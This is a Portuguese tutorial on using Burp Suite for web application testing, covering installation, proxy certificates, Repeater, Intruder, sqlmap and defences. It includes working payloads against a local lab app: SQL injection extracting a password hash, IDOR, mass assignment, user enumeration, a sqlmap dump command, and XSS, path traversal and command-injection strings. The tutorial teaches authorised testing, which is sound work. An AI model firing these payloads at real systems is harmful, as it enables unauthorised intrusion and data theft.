---
title: "Burp Suite: o que é, download e como usar (guia prático)"
description: "Burp Suite explicado: o que é, se é gratuito, download, certificado e primeira requisição. Depois Repeater, Intruder, payloads testados, extensões e defesas."
image: /burp-suite-web-application-penetration-testing.webp
draft: false
date: 2027-01-01
categories:
  - web-hacking
subcategories:
  - recon
tags:
  - burp suite
  - web fuzzing
  - web hacking
  - Web Application Security
  - Web Penetration Testing
featured: true
slug: burp-suite
keyword: burp suite
ai_label: translated
---
**Burp Suite é o programa que deixa você ver e alterar o que o navegador envia a um site.** É a ferramenta básica de quem procura falhas em aplicações web. Aqui você instala, faz a primeira requisição e aprende a encontrar SQL injection, IDOR e outros erros com requisições testadas.

## Para que serve o Burp Suite?

Serve para checar a segurança de sites, aplicações web e APIs. O programa fica no meio do caminho entre o navegador e o site: você vê cada requisição, para, altera e observa como o servidor responde. Esse tipo de programa se chama **[proxy](/pt/artigos/proxy/)**, e quem o desenvolve é a PortSwigger.

![Burp Suite fica entre o navegador e o site](data:image/svg+xml;base64,PHN2ZyB2aWV3Qm94PSIwIDAgNTYwIDM5MyIgeG1sbnM9Imh0dHA6Ly93d3cudzMub3JnLzIwMDAvc3ZnIiBmb250LWZhbWlseT0iQXJpYWwsIEhlbHZldGljYSwgc2Fucy1zZXJpZiIgZGF0YS1zcGVjPSJbJnF1b3Q7c2VxdWVuY2UmcXVvdDssIFsmcXVvdDtOYXZlZ2Fkb3IgfCBCdXJwIFN1aXRlIHwgU2l0ZSZxdW90OywgJnF1b3Q7MSAmZ3Q7IDIgfCBQcmXDp286IDEwMCZxdW90OywgJnF1b3Q7MiAmZ3Q7IDMgfCBQcmXDp28gYWx0ZXJhZG86IDEmcXVvdDssICZxdW90OzMgJmd0OyAyIHwgUmVzcG9zdGEgZG8gc2Vydmlkb3ImcXVvdDssICZxdW90OzIgJmd0OyAxIHwgUmVzcG9zdGEgcGFyYSBsZXIgb3UgYWx0ZXJhciZxdW90O11dIj4KICA8ZGVmcz4KICAgIDxtYXJrZXIgaWQ9ImFycm93IiB2aWV3Qm94PSIwIDAgMTAgMTAiIHJlZlg9IjkiIHJlZlk9IjUiIG1hcmtlcldpZHRoPSI4IiBtYXJrZXJIZWlnaHQ9IjgiIG9yaWVudD0iYXV0by1zdGFydC1yZXZlcnNlIj4KICAgICAgPHBhdGggZD0iTTAsMCBMMTAsNSBMMCwxMCB6IiBmaWxsPSIjZmZmZmZmIi8+CiAgICA8L21hcmtlcj4KICAgIDxtYXJrZXIgaWQ9ImFycm93UmVkIiB2aWV3Qm94PSIwIDAgMTAgMTAiIHJlZlg9IjkiIHJlZlk9IjUiIG1hcmtlcldpZHRoPSI4IiBtYXJrZXJIZWlnaHQ9IjgiIG9yaWVudD0iYXV0by1zdGFydC1yZXZlcnNlIj4KICAgICAgPHBhdGggZD0iTTAsMCBMMTAsNSBMMCwxMCB6IiBmaWxsPSIjZmYwMTAzIi8+CiAgICA8L21hcmtlcj4KICA8L2RlZnM+CiAgPHJlY3Qgd2lkdGg9IjU2MCIgaGVpZ2h0PSIzOTMiIGZpbGw9IiM2YjAwMDEiLz4KICA8bGluZSB4MT0iMTAxLjMzMyIgeTE9Ijc1IiB4Mj0iMTAxLjMzMyIgeTI9IjM4MSIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjEiIHN0cm9rZS1kYXNoYXJyYXk9IjYsNCIvPgogIDxsaW5lIHgxPSIyODAiIHkxPSI3NSIgeDI9IjI4MCIgeTI9IjM4MSIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjEiIHN0cm9rZS1kYXNoYXJyYXk9IjYsNCIvPgogIDxsaW5lIHgxPSI0NTguNjY3IiB5MT0iNzUiIHgyPSI0NTguNjY3IiB5Mj0iMzgxIiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMSIgc3Ryb2tlLWRhc2hhcnJheT0iNiw0Ii8+CiAgPHJlY3QgeD0iMTE3LjAzNSIgeT0iODkiIHdpZHRoPSIxNDcuMjY0IiBoZWlnaHQ9IjM1IiByeD0iNiIgZmlsbD0iIzAwMDAwMCIvPgogIDx0ZXh0IHg9IjE5MC42NjciIHk9IjExMSIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOCIgZm9udC13ZWlnaHQ9IjYwMCIgZmlsbD0iI2ZmZmZmZiI+MS4gUHJlw6dvOiAxMDA8L3RleHQ+CiAgPGxpbmUgeDE9IjEwMS4zMzMiIHkxPSIxMzgiIHgyPSIyNzYiIHkyPSIxMzgiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIzIiBtYXJrZXItZW5kPSJ1cmwoI2Fycm93KSIvPgogIDxyZWN0IHg9IjI2NS40NjMiIHk9IjE2MiIgd2lkdGg9IjIwNy43NCIgaGVpZ2h0PSIzNSIgcng9IjYiIGZpbGw9IiMwMDAwMDAiLz4KICA8dGV4dCB4PSIzNjkuMzMzIiB5PSIxODQiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMTgiIGZvbnQtd2VpZ2h0PSI2MDAiIGZpbGw9IiNmZmZmZmYiPjIuIFByZcOnbyBhbHRlcmFkbzogMTwvdGV4dD4KICA8bGluZSB4MT0iMjgwIiB5MT0iMjExIiB4Mj0iNDU0LjY2NyIgeTI9IjIxMSIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjMiIG1hcmtlci1lbmQ9InVybCgjYXJyb3cpIi8+CiAgPHJlY3QgeD0iMjQ2Ljc4MSIgeT0iMjM1IiB3aWR0aD0iMjQ1LjEwNSIgaGVpZ2h0PSIzNSIgcng9IjYiIGZpbGw9IiMwMDAwMDAiLz4KICA8dGV4dCB4PSIzNjkuMzMzIiB5PSIyNTciIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMTgiIGZvbnQtd2VpZ2h0PSI2MDAiIGZpbGw9IiNmZmZmZmYiPjMuIFJlc3Bvc3RhIGRvIHNlcnZpZG9yPC90ZXh0PgogIDxsaW5lIHgxPSI0NTguNjY3IiB5MT0iMjg0IiB4Mj0iMjg0IiB5Mj0iMjg0IiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMyIgbWFya2VyLWVuZD0idXJsKCNhcnJvdykiLz4KICA8cmVjdCB4PSIzNC45ODcxIiB5PSIzMDgiIHdpZHRoPSIzMTEuMzU5IiBoZWlnaHQ9IjM1IiByeD0iNiIgZmlsbD0iIzAwMDAwMCIvPgogIDx0ZXh0IHg9IjE5MC42NjciIHk9IjMzMCIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOCIgZm9udC13ZWlnaHQ9IjYwMCIgZmlsbD0iI2ZmZmZmZiI+NC4gUmVzcG9zdGEgcGFyYSBsZXIgb3UgYWx0ZXJhcjwvdGV4dD4KICA8bGluZSB4MT0iMjgwIiB5MT0iMzU3IiB4Mj0iMTA1LjMzMyIgeTI9IjM1NyIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjMiIG1hcmtlci1lbmQ9InVybCgjYXJyb3cpIi8+CiAgPHJlY3QgeD0iMjAiIHk9IjI0IiB3aWR0aD0iMTYyLjY2NyIgaGVpZ2h0PSI1MSIgcng9IjgiIGZpbGw9IiMwMDAwMDAiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIyIi8+CiAgPHRleHQgeD0iMTAxLjMzMyIgeT0iNTYuNSIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIyMCIgZm9udC13ZWlnaHQ9IjcwMCIgZmlsbD0iI2ZmZmZmZiI+TmF2ZWdhZG9yPC90ZXh0PgogIDxyZWN0IHg9IjE5OC42NjciIHk9IjI0IiB3aWR0aD0iMTYyLjY2NyIgaGVpZ2h0PSI1MSIgcng9IjgiIGZpbGw9IiMwMDAwMDAiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIyIi8+CiAgPHRleHQgeD0iMjgwIiB5PSI1Ni41IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjIwIiBmb250LXdlaWdodD0iNzAwIiBmaWxsPSIjZmZmZmZmIj5CdXJwIFN1aXRlPC90ZXh0PgogIDxyZWN0IHg9IjM3Ny4zMzMiIHk9IjI0IiB3aWR0aD0iMTYyLjY2NyIgaGVpZ2h0PSI1MSIgcng9IjgiIGZpbGw9IiMwMDAwMDAiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIyIi8+CiAgPHRleHQgeD0iNDU4LjY2NyIgeT0iNTYuNSIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIyMCIgZm9udC13ZWlnaHQ9IjcwMCIgZmlsbD0iI2ZmZmZmZiI+U2l0ZTwvdGV4dD4KPC9zdmc+Cg==)

Isso importa porque um site costuma confiar no que chega do navegador. Um campo bloqueado na página não está bloqueado na requisição: com o Burp você altera o valor e descobre se o servidor realmente faz a verificação.

| Ferramenta | O que faz |
| --- | --- |
| **Proxy** | Para, mostra e registra as requisições |
| **Repeater** | Reenvia uma requisição alterada à mão |
| **Intruder** | Testa automaticamente uma lista de valores |
| **Decoder** | Converte Base64, URL e outros formatos |
| **Comparer** | Mostra as diferenças entre duas respostas |
| **Sequencer** | Verifica se os tokens são previsíveis |
| **Scanner** | Procura vulnerabilidades sozinho, na versão paga |

## O Burp Suite é gratuito? Community e Professional

Sim, a **Community Edition** é gratuita e basta para aprender e testar manualmente. A **Professional** custa 499 dólares, preço conferido no site oficial em 1º de janeiro de 2027. A assinatura é pessoal e existe um teste gratuito.

| Função | Community | Professional |
| --- | --- | --- |
| Proxy, Repeater, Decoder, Comparer | Sim | Sim |
| Intruder | Versão demonstrativa | Completo |
| Salvar o projeto | Não | Sim |
| Scanner automático | Não | Sim |
| Collaborator para falhas cegas | Não | Sim |
| Busca em todo o projeto | Não | Sim |
| Extensões | Quase todas | Todas |

Escolha a Professional se trabalha para clientes: salvar o projeto e usar o Collaborator economiza horas. Existe também o **Burp Suite DAST**, pensado para empresas que verificam muitos sites automaticamente.

### Burp Suite Professional license key e crack

A chave de licença vem com a assinatura ou com o teste gratuito. As versões “crackeadas” no GitHub e em fóruns são um péssimo negócio: pelo Burp passam senhas, cookies e dados de clientes, e um programa modificado pode copiá-los.

## Burp Suite download e instalação

Baixe pelo **portswigger.net**. É preciso um sistema de 64 bits e pelo menos 4 GB de RAM, e o ideal são 16 GB para projetos grandes.

| Sistema | O que fazer |
| --- | --- |
| Windows | Baixe o instalador, abra e siga os passos |
| Mac | Escolha Intel ou Apple Silicon. O arquivo JAR no Apple Silicon não funciona |
| Linux | Baixe o instalador para a sua máquina, Intel ou ARM |
| Kali Linux | Instale o pacote `burpsuite` |

No Kali:

```bash
sudo apt update
sudo apt install burpsuite
burpsuite
```

Na primeira vez que abrir, escolha um projeto temporário, deixe as configurações sugeridas e clique em **Start Burp**.

## Como usar o Burp Suite? Sua primeira requisição

Para começar você não precisa configurar nada: o Burp tem um **navegador já pronto**.

1. Abra **Proxy → Intercept** e clique em **Open Browser**.
2. Acesse um site de teste que você tem permissão para checar.
3. Ative **Intercept on** e recarregue a página: a requisição para no Burp.
4. Altere um valor e clique em **Forward** para enviá-la, ou em **Drop** para descartá-la.
5. Volte para **Intercept off** e navegue normalmente.

Normalmente você vai trabalhar com a interceptação desligada. De qualquer forma, tudo fica em **Proxy → HTTP history**: use cada função do site como um usuário comum e depois releia as requisições com calma.

### Defina o escopo antes de testar

O **scope** é a lista dos sites que você pode testar. Clique com o botão direito em uma requisição e escolha **Add to scope**, depois filtre o histórico para ver só eles. Assim você não manda um ataque por engano para um serviço externo, como o de pagamentos.

## Certificado do Burp Suite para Firefox e Android

Com o navegador do Burp, pule esta etapa. Ela só serve se você usar outro navegador ou um celular: sem o certificado do Burp, os sites HTTPS dão erro.

**Firefox:**

1. Nas configurações de rede, coloque o proxy `127.0.0.1:8080`, também para HTTPS.
2. Com o Burp aberto, acesse `http://burpsuite` e baixe o **CA Certificate**.
3. Procure **Certificados** nas configurações, abra **Ver certificados → Autoridades** e clique em **Importar**.
4. Marque a confiança para sites e reinicie o Firefox.

**Android:** no Burp, crie um listener acessível pela rede e, no Wi-Fi do celular, defina como proxy o IP do PC. Exporte o certificado em formato DER, com extensão `.der`, e instale. A partir do **Android 7**, muitos apps não aceitam certificados adicionados pelo usuário, e alguns passos pedem um celular de teste com permissões de root.

> Use um perfil separado do navegador e remova o certificado quando terminar. Quem tivesse a chave privada do seu Burp poderia ler o seu tráfego.

## Repeater: encontrar falhas na mão

O Repeater é a ferramenta que você mais vai usar. No histórico, aperte **Ctrl+R**, mude só uma coisa, clique em **Send** e compare a resposta. Os exemplos vêm de uma aplicação de teste local, vulnerável de propósito.

### SQL injection

Uma aspa depois do número quebra a query, ou seja, a pergunta que o site faz ao banco de dados:

```http
GET /product?id=1' HTTP/1.1
Host: 127.0.0.1:8099
```

```text
HTTP/1.0 500 Internal Server Error

OperationalError: unrecognized token: "'"
```

O erro diz que o texto chega ao banco sem nenhum controle. Com `1 ORDER BY 4--` aparece outro erro, então as colunas são três. Aí você pede os dados de outra tabela:

```http
GET /product?id=0%20UNION%20SELECT%20NULL,username,password%20FROM%20users-- HTTP/1.1
Host: 127.0.0.1:8099
```

```text
HTTP/1.0 200 OK

admin: 5f4dcc3b5aa765d61d8327deb882cf99
```

Voltou o usuário admin com o hash da senha. Num teste de verdade, pare assim que tiver a prova: não precisa baixar todos os usuários.

### IDOR: ver os dados de outra pessoa

Alice tem o pedido 101. Troque o número por 102 e mantenha a sessão dela:

```http
GET /api/orders/102 HTTP/1.1
Host: 127.0.0.1:8099
```

```text
{"id": 102, "owner": "bob", "total": 9}
```

O servidor mostrou o pedido do Bob. Essa falha se chama **IDOR**: o site verifica quem você é, mas não se aquele objeto é seu. Sempre teste com duas contas suas.

### Mass assignment: virar admin com um campo a mais

A página deixa mudar só o nome. Acrescente à mão o campo do papel:

```http
POST /api/me HTTP/1.1
Host: 127.0.0.1:8099
Content-Type: application/json

{"name":"alice","role":"admin"}
```

```text
{"name": "alice", "role": "admin"}
```

O servidor salvou tudo o que recebeu. Para achar os nomes dos campos, olhe as outras respostas da API: muitas vezes elas já os mostram.

### Outros payloads para testar no Repeater

| Falha | O que enviar | Sinal |
| --- | --- | --- |
| XSS | `<img src=x onerror=alert(1)>` | Volta igual na página e o navegador o executa |
| Path traversal | `../../../../etc/hostname` | Você vê o conteúdo do arquivo |
| Command injection | `127.0.0.1;id` | Aparece o usuário do servidor |
| CSRF | A mesma requisição sem token | É aceita mesmo assim |
| Controle de acesso | A mesma requisição sem cookie | Você recebe os dados mesmo assim |

No endereço, lembre de codificar espaços e símbolos: selecione o texto e aperte **Ctrl+U**.

## Intruder: testar uma lista de valores

O Intruder repete a mesma requisição trocando um ponto, marcado com `§`. Envie a requisição com **Ctrl+I**.

| Tipo de ataque | Como funciona | Quando usar |
| --- | --- | --- |
| **Sniper** | Uma lista, um ponto por vez | Procurar IDs, arquivos, parâmetros |
| **Battering ram** | O mesmo valor em todos os pontos | Nome de usuário repetido duas vezes |
| **Pitchfork** | Várias listas que avançam juntas | Pares de usuário e senha já conhecidos |
| **Cluster bomb** | Todas as combinações | Poucos itens por lista, senão explode |

Exemplo: descobrir quais usuários existem. O ponto a trocar é o nome:

```http
POST /login HTTP/1.1
Host: 127.0.0.1:8099
Content-Type: application/x-www-form-urlencoded

username=§admin§&password=x
```

No laboratório, um usuário real responde `Wrong password`, um inventado `User not found`. Atenção: aqui status e tamanho são **idênticos**, 200 e 14. Quem ordena só pelo tamanho não vê nada, então use **Grep - Match** sobre o texto do erro.

Na Community o Intruder é mais lento de propósito. Para listas longas use ffuf. E antes de testar senhas, verifique se há bloqueio de contas: poucas tentativas podem deixar usuários legítimos sem acesso.

## Burp Suite e sqlmap juntos

Quando o Repeater levanta uma suspeita, salve a requisição em arquivo com **Copy to file** e passe para o sqlmap. Ele leva junto cookies e cabeçalhos:

```bash
sqlmap -r request.txt -p id --batch --dump -T users
```

No laboratório ele extraiu a tabela `users`, mas também provocou 39 erros no servidor. Em um site de produção, peça autorização antes e limite o teste ao parâmetro suspeito.

## Collaborator: as falhas que não respondem

Às vezes o servidor executa seu payload mas não mostra nada. O **Collaborator**, só na Professional, dá um endereço único. Você o insere na requisição com **Insert Collaborator payload**: se o servidor o contatar, você tem a prova.

É útil para SSRF (o servidor visita um endereço escolhido por você), XXE e command injection cega. Um simples contato DNS, porém, não basta: pode vir de um antivírus ou de um filtro. Veja quem fez a chamada e com qual protocolo.

## Extensões do Burp Suite para instalar

Ficam em **Extensions → BApp Store**. Estas funcionam também na Community:

| Extensão | Para que serve |
| --- | --- |
| **Autorize** | Repete cada requisição com um usuário menos privilegiado |
| **Param Miner** | Procura parâmetros ocultos |
| **JWT Editor** | Lê e altera tokens JWT |
| **Turbo Intruder** | Envia muitíssimas requisições, útil para race condition |
| **Logger++** | Registra e filtra as requisições de todas as ferramentas |

Comece pelo Autorize: erros de permissão são frequentes e nenhum scanner os entende bem.

## Scanner do Burp Suite Professional

Em **Dashboard → New scan**, informe o endereço e escolha um modo. O **Lightweight** leva no máximo 15 minutos e é um bom começo. O scanner envia dados reais nos formulários: pode criar pedidos, enviar e-mails ou apagar conteúdos. Exclua essas páginas e confira manualmente cada resultado.

## Como se defender desses ataques

Bloquear o Burp não adianta: o atacante só troca de ferramenta. O que importa é o que o servidor faz.

- **Verifique tudo no servidor**: preço, papel e dono nunca devem ser lidos a partir do navegador.
- **Use queries com parâmetros** contra SQL injection, e mostre aos usuários erros genéricos.
- **Aceite só os campos previstos**: um campo a mais deve ser recusado.
- **Dê a mesma resposta** para usuário inexistente e senha errada.
- **Limite as tentativas** de login e ative a verificação em duas etapas.

Nos logs, procure muitos erros 500 do mesmo endereço, números de pedido solicitados em sequência e aspas ou tags HTML nos parâmetros. O nome do programa, porém, é fácil de falsificar.

## Problemas comuns com Burp Suite

| Problema | Causa | Solução |
| --- | --- | --- |
| O site não carrega | A interceptação está ativa | Clique em Forward ou desligue a interceptação |
| Erro de certificado | Falta o certificado do Burp | Importe-o entre as autoridades |
| Nenhuma requisição no histórico | O navegador não usa o proxy | Confira endereço e porta, ou use o do Burp |
| Porta 8080 ocupada | Outro programa a está usando | Mude a porta nas configurações do Proxy |
| Um app do celular não funciona | Aceita só o próprio certificado | Use uma versão de teste do app ou um dispositivo de laboratório |
| O Burp está lento | Pouca memória ou tráfego excessivo | Defina o escopo e feche as abas desnecessárias |

## Burp Suite ou OWASP ZAP: as alternativas

| Programa | Escolha se |
| --- | --- |
| Burp Suite Community | Quer aprender testes manuais, com muitos guias disponíveis |
| Burp Suite Professional | Faz testes profissionalmente |
| ZAP | Quer um scanner gratuito e open source |
| Caido | Procura um proxy mais recente e leve |

Para quem está começando, o conselho é o Burp Community: laboratórios e guias quase sempre se baseiam nele. O ZAP é a escolha certa quando você precisa de um scanner sem gastar.

## Onde fazer um curso de Burp Suite? Academy e certificação

A **[Web Security Academy](https://portswigger.net/web-security)** da PortSwigger é gratuita e tem laboratórios práticos no navegador. Comece por SQL injection, controle de acesso e XSS: bastam o Proxy e o Repeater.

A certificação se chama **Burp Suite Certified Practitioner (BSCP)**. Vale por cinco anos e, para fazer o exame, é preciso ter uma assinatura Professional ativa.

## Perguntas frequentes

**Usar o Burp Suite é legal?** Sim. É ilegal usá-lo em sites de outras pessoas sem permissão por escrito. Para treinar, escolha os laboratórios gratuitos.

**O Burp Suite é um scanner de vulnerabilidades?** Também, mas só na Professional. Na Community você encontra as falhas na mão.

**O Burp Suite ainda é usado?** Sim, é uma das ferramentas mais usadas em testes de aplicações web e é atualizada com frequência.

**Quais são as limitações do Burp Suite?** A Community não salva projetos, a Professional é paga, e nenhuma das duas entende sozinha a lógica do seu site.

**O Burp Suite funciona online?** Não, é um programa para instalar no computador.

## Fontes

- [PortSwigger: edições e preço do Burp Suite](https://portswigger.net/burp/pro)
- [PortSwigger Docs: instalar o Burp Suite](https://portswigger.net/burp/documentation/desktop/getting-started/system-requirements)
- [PortSwigger Docs: certificado do proxy](https://portswigger.net/burp/documentation/desktop/external-browser-config/certificate)
